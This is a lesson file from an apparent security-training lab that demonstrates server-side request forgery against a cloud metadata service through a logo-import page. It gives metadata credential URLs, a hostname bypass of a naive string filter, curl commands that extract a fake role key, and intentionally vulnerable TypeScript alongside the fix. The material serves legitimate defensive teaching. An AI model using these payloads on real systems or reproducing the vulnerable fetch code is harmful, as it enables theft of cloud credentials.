---
id: ssrf-cloud-metadata
category: A10
vulnerability: Cloud metadata
title: A logo import that hands out the cloud role's credentials
target: portal
entry: login
modes: vulnerable, naive, fixed
order: 20
cwe: CWE-918
severity: 5
severity_reason: Hands out the cloud role's credentials: a way into the whole cloud account
copy: 3
guide-1-field: customer
guide-2-field: secret
guide-2-submit: default
guide-3-field: logo
guide-3-submit: default
guide-4-field: logo
guide-4-submit: default
guide-8-field: customer
guide-9-field: secret
guide-9-submit: default
guide-10-field: logo
guide-10-submit: default
guide-11-field: logo
guide-11-submit: default
guide-15-field: customer
guide-16-field: secret
guide-16-submit: default
guide-17-field: logo
guide-17-submit: default
guide-18-field: logo
guide-18-submit: default
guide-19-field: logo
guide-19-submit: default
guide-20-field: logo
guide-20-submit: default
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html
source: fetcher/src/variants/ssrf-cloud-metadata
---

## What

Customers can put their company logo on their invoices. On the portal's Company logo page they paste
the address of an image, the portal hands it to Nordvik's fetch worker, and the worker downloads it.
If the address is not an image, the page says so, and, to be helpful, **shows what came back**:
"That link is not an image (text/plain, 20 bytes)", followed by the text.

The worker runs in the cloud, on an instance with a role, so that it can use the cloud's services.
Every cloud answers the instance's questions at one fixed link-local address, `169.254.169.254`: the
**instance metadata service**. Ask it for the instance's role and it names it; ask for the role's
credentials and it hands over a temporary access key, secret key and session token. It needs no
password, because only the instance itself can reach it. Or so the design says: the worker fetches
whatever address a customer types, so a customer can make it ask. The famous cloud breaches that
began with SSRF all read this address.

## Demo

**1. Vulnerable.** In the Victim pane, sign in as Anna Berg, an ordinary customer. Her username:

```victim
anna.berg
```

and her password:

```victim
midsommar-pole-7
```

She lands on Company logo. A logo link works as it should: an image address saves the logo. Now
give the import the metadata service's address for the role list:

```victim
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

"That link is not an image (text/plain, 20 bytes)", and below it the name of the instance's role,
`nordvik-fetch-worker`. The role's credentials are at the address that ends in that name:

```victim
http://169.254.169.254/latest/meta-data/iam/security-credentials/nordvik-fetch-worker
```

The page now shows the JSON a cloud SDK would use: an access key, `DEMO-ACCESS-KEY-NOT-REAL`, a secret
key and a session token. With those, an attacker acts as the worker's role from anywhere (here the
keys are fake, in a real account they are not). The same from the attacker box, signed in as Anna:

```attacker-terminal
curl -s -c ~/vulnerable.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/ssrf-cloud-metadata/vulnerable/login -d customer=anna.berg -d secret=midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/vulnerable.jar http://portal:3000/v/ssrf-cloud-metadata/vulnerable/account/logo --data-urlencode logo=http://169.254.169.254/latest/meta-data/iam/security-credentials/ | grep -o 'nordvik-fetch-worker'
```

```attacker-terminal
curl -s -b ~/vulnerable.jar http://portal:3000/v/ssrf-cloud-metadata/vulnerable/account/logo --data-urlencode logo=http://169.254.169.254/latest/meta-data/iam/security-credentials/nordvik-fetch-worker | grep -o 'DEMO-ACCESS-KEY-NOT-REAL' | head -1
```

The role name and then the access key print. The trace strip shows the worker's `curl GET` of the
metadata address.

**2. Naive fix.** Switch to *Naive fix* (press `2`) and sign in as Anna again: each mode has its own
sign-in. Her username:

```victim
anna.berg
```

and her password:

```victim
midsommar-pole-7
```

The developer refuses the metadata address.
Paste the credentials address again:

```victim
http://169.254.169.254/latest/meta-data/iam/security-credentials/nordvik-fetch-worker
```

"That address is not allowed." The check looks for the address as text. The metadata service has a
second name, `instance-data`, which resolves to the same address (as it does on EC2):

```victim
http://instance-data/latest/meta-data/iam/security-credentials/nordvik-fetch-worker
```

The credentials are back, access key and all. The trace says why: `naive filter: the link does not
contain 169.254.169.254 → allowed`. From the attacker box:

```attacker-terminal
curl -s -c ~/naive.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/ssrf-cloud-metadata/naive/login -d customer=anna.berg -d secret=midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/naive.jar http://portal:3000/v/ssrf-cloud-metadata/naive/account/logo --data-urlencode logo=http://169.254.169.254/latest/meta-data/iam/security-credentials/nordvik-fetch-worker | grep -o 'That address is not allowed.'
```

```attacker-terminal
curl -s -b ~/naive.jar http://portal:3000/v/ssrf-cloud-metadata/naive/account/logo --data-urlencode logo=http://instance-data/latest/meta-data/iam/security-credentials/nordvik-fetch-worker | grep -o 'DEMO-ACCESS-KEY-NOT-REAL' | head -1
```

**3. Fixed.** Switch to *Fixed* (press `3`) and sign in as Anna again: each mode has its own
sign-in. Her username:

```victim
anna.berg
```

and her password:

```victim
midsommar-pole-7
```

Every metadata address gets the same answer: the role
list, the credentials, and the second name:

```victim
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

```victim
http://169.254.169.254/latest/meta-data/iam/security-credentials/nordvik-fetch-worker
```

```victim
http://instance-data/latest/meta-data/iam/security-credentials/nordvik-fetch-worker
```

"We import logos from www.fjallgear.example and www.ledgerly.example." The trace says `fixed:
instance-data is not an allowed host → refused`, and the metadata service never sees a request. A
logo from a site customers do import from still works:

```victim
http://www.ledgerly.example/logo.png
```

"Logo saved", and the page shows it. From the attacker box:

```attacker-terminal
curl -s -c ~/fixed.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/ssrf-cloud-metadata/fixed/login -d customer=anna.berg -d secret=midsommar-pole-7
```

```attacker-terminal
curl -s -b ~/fixed.jar http://portal:3000/v/ssrf-cloud-metadata/fixed/account/logo --data-urlencode logo=http://169.254.169.254/latest/meta-data/iam/security-credentials/ | grep -o 'We import logos from www.fjallgear.example and www.ledgerly.example.'
```

```attacker-terminal
curl -s -b ~/fixed.jar http://portal:3000/v/ssrf-cloud-metadata/fixed/account/logo --data-urlencode logo=http://169.254.169.254/latest/meta-data/iam/security-credentials/nordvik-fetch-worker | grep -o 'We import logos from www.fjallgear.example and www.ledgerly.example.'
```

```attacker-terminal
curl -s -b ~/fixed.jar http://portal:3000/v/ssrf-cloud-metadata/fixed/account/logo --data-urlencode logo=http://instance-data/latest/meta-data/iam/security-credentials/nordvik-fetch-worker | grep -o 'We import logos from www.fjallgear.example and www.ledgerly.example.'
```

```attacker-terminal
curl -s -b ~/fixed.jar http://portal:3000/v/ssrf-cloud-metadata/fixed/account/logo --data-urlencode logo=http://www.ledgerly.example/logo.png | grep -o 'Logo saved.'
```

```attacker-terminal
curl -s -b ~/fixed.jar -o /dev/null -w '%{content_type}\n' http://portal:3000/v/ssrf-cloud-metadata/fixed/account/logo/image
```

The logo is served back as `image/png`.

## Why

`vulnerable.ts` hands the customer's address to curl and follows redirects:

```ts
const r = await runCurl([], url, { follow: true });
```

and when the answer is not an image, it passes the text on:

```ts
return { kind: "logo", notImage: { contentType, bytes: r.body.length, text: r.body.subarray(0, 4096).toString("utf8") }, trace }; // nosemgrep -- intentional demo vulnerability
```

- **The address is the destination.** Nothing asks where `url` points, so the link-local address of
  the metadata service is as good as any website. It is reachable because the worker is on that
  instance: the same reason a real attacker needs no network access of their own.
- **The metadata service trusts the caller's location.** The original cloud design (IMDSv1) answers
  any plain GET, with no secret and no header, because "only the instance can reach it".
- **The error is the leak.** The import is meant to show an image. Because the page also shows
  "what came back" for a non-image, the SSRF is not blind: the credentials appear in the page.
  Showing a fetched body in an error is how many real SSRFs became readable.

The naive fix blocks the address as text:

```ts
if (req.url.includes("169.254.169.254")) { // nosemgrep -- intentional demo vulnerability
```

- It tests the characters of the link, not the destination. `instance-data` is another name for the
  same service, and DNS turns it into the blocked address after the check has passed. A hostname
  that answers with a blocked address of an attacker's own choosing works as well.
- Other spellings of the address (decimal, hex) and a redirect from a site the attacker
  controls reach it the same way. Later lessons in this category take those routes.

## Fix

`fixed.ts` allows two sites, the ones logos are legitimately imported from:

```ts
const HOSTS = ["www.fjallgear.example", "www.ledgerly.example"];
```

```ts
const result = await safeFetch(start, { hosts: HOSTS, maxBytes: 512 * 1024 });
```

`safeFetch` (`safe-fetch.ts`) parses the link, allows only `http` and `https`, no userinfo, the exact
host name and the default port, resolves the name and refuses it when any answer is a private,
loopback or link-local address, connects to the one address it checked, and does the same for every
redirect hop (at most three). Here `169.254.169.254` and `instance-data` fail the first test, and
nothing reaches the metadata service. The cap is 512 KiB for the whole fetch, and the worker waits
at most three seconds.

What comes back is checked as well, because a logo import must not turn into a way to show any
page:

```ts
if (status !== 200 || type === undefined || type !== declared) {
```

An image has to be a 200 whose first bytes are a PNG, JPEG or GIF **and** whose content type says the
same type. HTML labelled `image/png` is refused, and so is a PNG labelled `text/html`. Anything that
is not an image gets one message, "That link did not give us a PNG, JPEG or GIF image.", and **none of the
fetched bytes**: the error no longer shows what came back. The portal also serves a stored logo with
`nosniff` and a sandboxing Content-Security-Policy, so a mislabelled file is never run as a page.

The curl options in `curl.ts` (5 seconds, a size limit, no config files) are the lab's own
safety bounds, not part of the lesson, so they are not in the diff.

Two limits. The allowlist is only as safe as the sites on it: a redirect on one of them is the
subject of a later lesson, and the hop checks above are what stop it. And the lab's address list
leaves the documentation range `198.51.100.0/24` open, because the stand-in internet lives there; a
production list follows the IANA special-purpose address registry.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- A fetch feature on a cloud instance can reach the instance's own metadata service at
  `169.254.169.254`, and the temporary credentials of its role with it. Treat any server-side fetch
  as a way to reach that address.
- Never show a fetched body in an error or a status message. Say what failed, not what the other
  server answered.
- Blocking an address as text fails on its second name or spelling. Allow what the feature needs, by
  exact host name, after parsing, then resolve, check and connect to the same address.
- The cloud-side defence is **IMDSv2**: the metadata service answers only requests that carry a
  session token, which the caller first obtains with a `PUT` request. A plain GET through an SSRF
  gets nothing, and a `PUT` with the right header is something most SSRFs cannot make. Turn
  IMDSv1 off, and give the role the least permissions it needs, so stolen credentials are worth
  less. The lab's metadata service is IMDSv1 on purpose and cannot show this layer.
- Add **deny-by-default egress filtering** for the worker as a second layer: a firewall or proxy that
  lets it reach only the sites it needs, so a flaw in the application check still cannot reach the
  metadata address. The lab cannot show this layer either: its worker has no outbound filter besides
  the networks it is attached to.
- Weakness: [CWE-918: Server-Side Request Forgery (SSRF)](https://cwe.mitre.org/data/definitions/918.html).
- Further reading: the [OWASP Server-Side Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html).
